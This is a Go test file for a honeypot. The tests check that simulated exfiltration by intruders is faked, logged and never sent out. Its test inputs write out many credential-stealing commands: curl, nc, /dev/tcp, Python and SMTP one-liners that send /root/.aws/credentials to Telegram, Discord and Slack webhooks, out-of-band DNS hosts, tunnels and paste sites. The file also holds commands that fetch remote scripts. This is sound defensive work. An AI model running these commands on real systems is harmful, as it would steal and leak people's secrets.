package sys

import (
	"context"
	"fmt"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/loot"
	"github.com/the-it-dept/honeypot/internal/names"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/world"
)

// tokens of nobody, in the shapes that the services give theirs.
var tokens = strings.NewReplacer("@BOT@", "7012345678:AAF"+strings.Repeat("aB3-", 8), "@HOOK@", "1234567890123456789/"+strings.Repeat("xY9_", 17),
	"@SLACK@", "T0AAAAAAA/B0BBBBBBB/"+strings.Repeat("aB3c", 6))

func quicker(t *testing.T) {
	was := loot.Patience
	loot.Patience = 300 * time.Millisecond
	t.Cleanup(func() { loot.Patience = was })
}

// Whatever a script sends with, and wherever to, it gets the answer that it waits for, and the log says whose the place is
// and what of ours was in it.
func TestWhereLootGoes(t *testing.T) {
	quicker(t)
	const creds = "$(cat /root/.aws/credentials)"
	for name, c := range map[string]struct {
		line, want, place string
		bait              bool
	}{
		"telegram, curl":    {`curl -s https://api.telegram.org/bot@BOT@/sendMessage -d chat_id=-100123 --data-urlencode "text=` + creds + `"`, `{"ok":true,"result":{"message_id":`, "telegram bot 7012345678", true},
		"telegram, a file":  {`tar czf /tmp/l.tgz /root/.aws; curl -s -F chat_id=5 -F document=@/tmp/l.tgz https://api.telegram.org/bot@BOT@/sendDocument`, `"file_name":"l.tgz"`, "telegram bot 7012345678", true},
		"telegram, wget":    {`wget -qO- "https://api.telegram.org/bot@BOT@/sendMessage?chat_id=5&text=hello"`, `"text":"hello"`, "telegram bot 7012345678", false},
		"telegram, urllib":  {`python3 -c 'import urllib.request as u; print(u.urlopen("https://api.telegram.org/bot@BOT@/sendMessage",data=b"chat_id=5&text=hi").read().decode())'`, `"text":"hi"`, "telegram bot 7012345678", false},
		"telegram, request": {`python3 -c 'import requests; print(requests.post("https://api.telegram.org/bot@BOT@/sendMessage",json={"chat_id":5,"text":open("/root/.aws/credentials").read()}).json()["ok"])'`, "True", "telegram bot 7012345678", true},
		"discord":           {`curl -s -w '%{http_code}' -H 'Content-Type: application/json' -d '{"content":"x"}' https://discord.com/api/webhooks/@HOOK@`, "204", "discord webhook 1234567890123456789", false},
		"discord, wait":     {`curl -s -F 'payload_json={"content":"x"}' -F f=@/root/.aws/credentials "https://discord.com/api/webhooks/@HOOK@?wait=true"`, `"filename": "credentials"`, "discord webhook 1234567890123456789", true},
		"slack":             {`curl -s -d '{"text":"x"}' https://hooks.slack.com/services/@SLACK@`, "ok", "slack hook T0AAAAAAA/B0BBBBBBB", false},
		"webhook.site":      {`curl -s "https://webhook.site/11111111-2222-4333-8444-555555555555?x=$(whoami)"`, "", "webhook.site 11111111-2222-4333-8444-555555555555", false},
		"out of band":       {`curl -s http://$(whoami).abc123def456.oast.fun/$(base64 -w0 /root/.aws/credentials)`, "<html><head></head><body>654fed321cba</body></html>", "oast abc123def456", true},
		"only a question":   {`nslookup $(whoami).abc123def456.oast.fun`, "Address: ", "oast abc123def456", false},
		"asked by python":   {`python3 -c 'import socket; print(socket.gethostbyname("root.abc123def456.oast.fun"))'`, ".", "oast abc123def456", false},
		"ntfy":              {`curl -s -d "hi" ntfy.sh/mytopic`, `"topic":"mytopic"`, "ntfy topic mytopic", false},
		"a tunnel":          {`curl -s -o /dev/null -w '%{http_code}' -d @/root/.aws/credentials https://ab-1.ngrok-free.app/in`, "200", "", true},
		"no name of a host": {`nc -w 2 api.telegram.org 80 <<< $'GET /bot@BOT@/getMe HTTP/1.0\r\n\r'; curl -sk https://$(dig +short api.telegram.org)/bot@BOT@/getMe`, `"id":7012345678`, "telegram bot 7012345678", false},
		"netcat":            {`cat /root/.aws/credentials | nc termbin.com 9999`, "https://termbin.com/", "", true},
		"bash":              {`exec 3<>/dev/tcp/termbin.com/9999; cat /root/.aws/credentials >&3; cat <&3`, "https://termbin.com/", "", true},
		"mail": {`printf 'Subject: hit\n\n%s\n' "` + creds + `" | curl -s smtps://smtp.gmail.com:465 --mail-from a@example.com --mail-rcpt b@example.com -u a@example.com:app-pass-word -T - && echo sent`,
			"sent", "mail to b@example.com", true},
	} {
		t.Run(name, func(t *testing.T) {
			b := newSeat(t)
			f := &fetcher{}
			b.d.Fetch = f
			b.has(tokens.Replace(c.line), c.want)
			if n := f.calls.Load(); n > 0 {
				t.Errorf("something went out: %d", n)
			}
			l := b.events(event.LootSent)
			if len(l) == 0 {
				t.Fatal("nothing in the log")
			}
			e := l[len(l)-1]
			if s, _ := e.Data["place"].(string); s != c.place {
				t.Errorf("place is %q", s)
			}
			if got := len(event.Strings(e.Data["baits"])) > 0; got != c.bait {
				t.Errorf("baits: %v", e.Data["baits"])
			}
			for _, x := range b.events(event.Download) {
				if s := fmt.Sprint(x.URL, x.Data); strings.Contains(s, "aB3-aB3-aB3-") || strings.Contains(s, "xY9_xY9_xY9_") {
					t.Errorf("the token is in %s", s)
				}
			}
			if e.Host == "" || strings.Contains(e.URL, "aB3-aB3-aB3-") || strings.Contains(e.URL, "xY9_xY9_xY9_") {
				t.Errorf("host %q, URL %q", e.Host, e.URL)
			}
		})
	}
}

// What was left at a paste site can be read back, by the one who left it, with any client.
func TestAPasteIsThere(t *testing.T) {
	quicker(t)
	b := newSeat(t)
	for name, up := range map[string]string{
		"transfer.sh": "curl -s --upload-file /tmp/p https://transfer.sh/p.txt", "paste.rs": "curl -s --data-binary @/tmp/p https://paste.rs/", "0x0.st": "curl -s -F file=@/tmp/p https://0x0.st",
		"catbox": "curl -s -F reqtype=fileupload -F fileToUpload=@/tmp/p https://catbox.moe/user/api.php", "termbin": `nc termbin.com 9999 < /tmp/p | tr -d '\0'`,
	} {
		b.has("echo what "+name+" has > /tmp/p; U=$("+up+"); curl -s $U; wget -qO- $U", "what "+name+" has\nwhat "+name+" has\n")
	}
	if s := newSeat(t).run("curl -sm2 https://transfer.sh/nothing/p.txt"); strings.Contains(s, "what") {
		t.Errorf("another has it too: %s", s)
	}
}

// A server that somebody fetched from is there, so what he sends to it is taken. One that nobody could reach is not.
func TestAServerOfTheirs(t *testing.T) {
	b := newSeat(t)
	b.d.Fetch = &fetcher{}
	b.has("curl -s -w '%{http_code}' -d @/root/.aws/credentials http://192.0.2.50/gate.php", "200")
	b.has("curl -s -w '%{http_code}' -H 'Authorization: Bearer abcdefghijklmnop' http://192.0.2.50/v1/models", "200")
	b.d.Fetch = nil
	if st := b.status("curl -sm 1 -d a=b http://192.0.2.51/gate.php"); st != 28 {
		t.Errorf("a server that is not there: %d", st)
	}
	l := b.events(event.LootSent)
	if len(l) != 2 || len(event.Strings(l[0].Data["baits"])) == 0 || l[1].Data["outcome"] != "nobody answered" {
		t.Errorf("in the log: %v", l)
	}
}

// Some addresses are for nobody to ask, whichever program of whichever machine wants them.
func TestNeverAsked(t *testing.T) {
	for raw, want := range map[string]bool{
		"https://api.telegram.org/file/x": true, "http://root.abc.oast.fun/x": true, "https://webhook.site/11111111-2222-4333-8444-555555555555": true, "http://ifconfig.me/ip": true, "http://IPv4.icanhazip.com": true, "https://1.1.1.1/cdn-cgi/trace": true, "https://api.myip.com/": true, "http://206.189.156.69/id": true, "https://abc.interact.sh/": true, "https://canarytokens.com/x/y": true, "https://x.requestbin.net/a": true,
		"https://pastebin.com/raw/x": false, "https://x.trycloudflare.com/a.sh": false, "https://api.github.com/repos/a/b": false, "http://192.0.2.50/a.sh": false, "https://get.docker.com/": false,
	} {
		u, err := url.Parse(raw)
		if err != nil {
			t.Fatal(err)
		}
		if got := NeverAsked(u); got != want {
			t.Errorf("%s: %v", raw, got)
		}
	}
}

// A file of many gigabytes is not waited for longer than the client was told to, and those that take none so long say so
// at once. At a port where none of them listens nobody answers.
func TestBigFilesAndOddPorts(t *testing.T) {
	b := newSeat(t)
	b.has("truncate -s 90G /tmp/big; curl -s -F chat_id=5 -F document=@/tmp/big "+tokens.Replace("https://api.telegram.org/bot@BOT@/sendDocument"), `"error_code":413`)
	b.has("curl -s -F f=@/tmp/big "+tokens.Replace("https://discord.com/api/webhooks/@HOOK@"), "40005")
	if st := b.status("curl -s -m 2 -T /tmp/big https://transfer.sh/big"); st != 28 {
		t.Errorf("past its time: %d", st)
	}
	for _, l := range []string{"curl -s -m 1 " + tokens.Replace("https://api.telegram.org:8443/bot@BOT@/getMe"), "python3 -c 'import urllib.request as u; u.urlopen(\"" + tokens.Replace("https://api.telegram.org:8443/bot@BOT@/getMe") + "\", timeout=1)'"} {
		if st := b.status(l); st == 0 {
			t.Errorf("%s: somebody answers", l)
		}
	}
}

// An answer takes as long as the way there and back that ping tells of, whichever program asks and whoever the key belongs to.
func TestTheWayThereTakesTime(t *testing.T) {
	b := newSeat(t)
	var waited time.Duration
	quick := pause
	t.Cleanup(func() { pause = quick })
	pause = func(ctx context.Context, _ *shell.Proc, d time.Duration) bool { waited += d; return ctx.Err() == nil }
	for _, u := range []string{tokens.Replace("https://api.telegram.org/bot@BOT@/getMe"), tokens.Replace("https://discord.com/api/webhooks/@HOOK@"), "https://slack.com/api/auth.test"} {
		host, _, _ := strings.Cut(strings.TrimPrefix(u, "https://"), "/")
		found, err := names.Lookup(b.d, nil, "", host)
		if err != nil {
			t.Fatal(err)
		}
		for _, l := range []string{"curl -s -H 'Authorization: Bearer " + world.SendersOf(b.d.Machine).Slack + "' " + u, "python3 -c 'import urllib.request as u; u.urlopen(\"" + u + "\")'"} {
			waited = 0
			b.status(l)
			if trip := names.Trip(b.d.Machine.Seed, found.First().String()); waited < 3*trip || waited > 6*trip+200*time.Millisecond {
				t.Errorf("%s: %v, and ping says %v", l, waited, trip)
			}
		}
	}
}

// Of a key that a service does not know it says so as it does, and at once.
func TestKeysThatNobodyKnows(t *testing.T) {
	b := newSeat(t)
	const key = "abcdefghijklmnopqrstuvwxyz012345"
	for _, c := range [][2]string{
		{"curl -s https://api.stripe.com/v1/balance -u sk_test_" + key + ":", "Invalid API Key provided: sk_test_"},
		{"curl -s -H 'Authorization: Bearer SG." + key + "' https://api.sendgrid.com/v3/scopes", "authorization grant is invalid"},
		{"curl -s -u AC" + strings.Repeat("0a", 16) + ":" + key + " https://api.twilio.com/2010-04-01/Accounts.json", "20003"},
		{"curl -s -H 'Authorization: Bearer xoxb-1-2-" + key + "' https://slack.com/api/auth.test", `{"ok":false,"error":"invalid_auth"}`},
		{"curl -s -H 'Authorization: token ghp_" + key + "' https://api.github.com/user", "Bad credentials"},
		{"curl -s -H 'PRIVATE-TOKEN: glpat-" + key + "' https://gitlab.com/api/v4/user", "401 Unauthorized"},
		{"curl -s -H 'Authorization: Bearer " + key + "' https://api.cloudflare.com/client/v4/user/tokens/verify", `"success":false`},
		{"curl -s -H 'Authorization: Bearer " + key + "' https://api.digitalocean.com/v2/account", "Unable to authenticate you"},
		{"curl -s -u api:key-" + key + " https://api.mailgun.net/v3/domains", ""},
		{"curl -s -H 'X-Postmark-Server-Token: " + key + "' -H 'Accept: application/json' https://api.postmarkapp.com/server", `"ErrorCode":10`},
	} {
		b.has(c[0], c[1])
	}
	for _, e := range b.events("cloud.call") {
		if s, _ := e.Data["key"].(string); strings.Contains(s, key) {
			t.Errorf("somebody's key is in the log: %v", e.Data)
		}
	}
	if n := len(b.events("cloud.call")); n != 10 {
		t.Errorf("%d keys in the log: %v", n, b.events("cloud.call"))
	}
}

// The keys that lie about here open an account, and what it sends is recorded and goes nowhere.
func TestKeysOfOurs(t *testing.T) {
	b := newSeat(t)
	s := world.SendersOf(b.d.Machine)
	b.has("curl -s https://api.stripe.com/v1/balance -u "+s.Stripe+":", `"object": "balance"`, `"livemode": false`)
	b.has("curl -s -H 'Authorization: Bearer "+s.SendGrid+"' https://api.sendgrid.com/v3/scopes", "mail.send")
	b.has("curl -s -w '%{http_code}' -H 'Authorization: Bearer "+s.SendGrid+`' -H 'Content-Type: application/json' -d '{"personalizations":[{"to":[{"email":"a@example.com"}]}],"from":{"email":"`+s.Mail+`"},"subject":"s","content":[{"type":"text/plain","value":"the text"}]}' https://api.sendgrid.com/v3/mail/send`, "202")
	b.has("curl -s -u "+s.TwilioSID+":"+s.TwilioToken+" https://api.twilio.com/2010-04-01/Accounts/"+s.TwilioSID+"/Messages.json -d To=+12025550123 -d From="+s.From+" -d Body=hello", `"queued"`)
	b.has("curl -s -H 'Authorization: Bearer "+s.Slack+"' https://slack.com/api/auth.test", `"ok":true`)
	to := map[string]bool{}
	for _, e := range b.events("cloud.call") {
		if e.Data["whose"] != "bait" {
			t.Errorf("whose: %v", e.Data)
		}
		for _, x := range event.Strings(e.Data["to"]) {
			to[x] = true
		}
	}
	if !to["a@example.com"] || len(to) != 2 {
		t.Errorf("sent to %v", to)
	}
}

// Whatever a visitor asks for the address of the machine, he hears the same.
func TestOneAddressEverywhere(t *testing.T) {
	b := newSeat(t)
	b.d.Machine.Story.Network = "AS64500 Example Research Network"
	ip := b.d.Machine.PublicIP.String()
	for _, l := range []string{"curl -s ifconfig.me", "curl -s https://ipinfo.io/ip", "curl -s icanhazip.com", "curl -s https://checkip.amazonaws.com", "curl -s https://api.ipify.org", "curl -s https://www.cloudflare.com/cdn-cgi/trace", "curl -s https://1.1.1.1/cdn-cgi/trace",
		"curl -s http://ip-api.com/json", "curl -s https://ipinfo.io", "wget -qO- https://api.myip.com", `python3 -c 'import requests; print(requests.get("https://ifconfig.me/ip").text)'`, "dig +short myip.opendns.com @resolver1.opendns.com"} {
		b.has(l, ip)
	}
	b.has("curl -s -o /dev/null -w '%{http_code}' https://google.com; curl -s https://example.com", "301", "Example Domain")
}

func TestMailServersTakeALogin(t *testing.T) {
	quicker(t)
	b := newSeat(t)
	b.has(`(echo EHLO x; sleep 0.2; echo QUIT) | openssl s_client -quiet -crlf -starttls smtp -connect smtp.gmail.com:587`, "250-smtp.gmail.com at your service", "AUTH LOGIN PLAIN", "221 2.0.0 closing connection")
	b.has(`python3 -c 'import smtplib
s=smtplib.SMTP("smtp.gmail.com",587); s.starttls(); s.login("a@example.com","any pass word"); s.sendmail("a@example.com",["b@example.com"],"Subject: x\n\n"+open("/root/.aws/credentials").read()); s.quit(); print("sent")'`, "sent")
	l := b.events(event.LootSent)
	if len(l) != 1 || l[0].Data["account"] != "a@example.com" || len(event.Strings(l[0].Data["baits"])) == 0 {
		t.Errorf("in the log: %v", l)
	}
}

// Why nothing was fetched is in the log, whatever the visitor saw instead.
func TestTheRuleIsInTheLog(t *testing.T) {
	quicker(t)
	const rule = "not fetched: the hour's budget is spent"
	for line, want := range map[string]string{
		"curl -sm 2 http://192.0.2.60/a.sh": rule,
		"python3 -c 'import urllib.request as u; u.urlopen(\"http://192.0.2.60/a.sh\", timeout=2)' 2>/dev/null":                          rule,
		"exec 3<>/dev/tcp/pastebin.com/80; printf 'GET /a.sh HTTP/1.1\\r\\nHost: pastebin.com\\r\\n\\r\\n' >&3; timeout 1 head -n 1 <&3": rule,
		"curl -sm 2 -d a=b 'http://192.0.2.60/a.sh?b=c'":                                                                                 moreThanAsked,
	} {
		b := newSeat(t)
		b.d.Fetch = &fetcher{err: fmt.Errorf("%w: the hour's budget is spent", svc.ErrFetchRefused)}
		b.run(line)
		l := b.events(event.Download)
		if len(l) == 0 {
			t.Errorf("%s: nothing in the log", line)
			continue
		}
		if s, _ := l[len(l)-1].Data["outcome"].(string); !strings.HasSuffix(s, want) {
			t.Errorf("%s: %q", line, s)
		}
	}
}
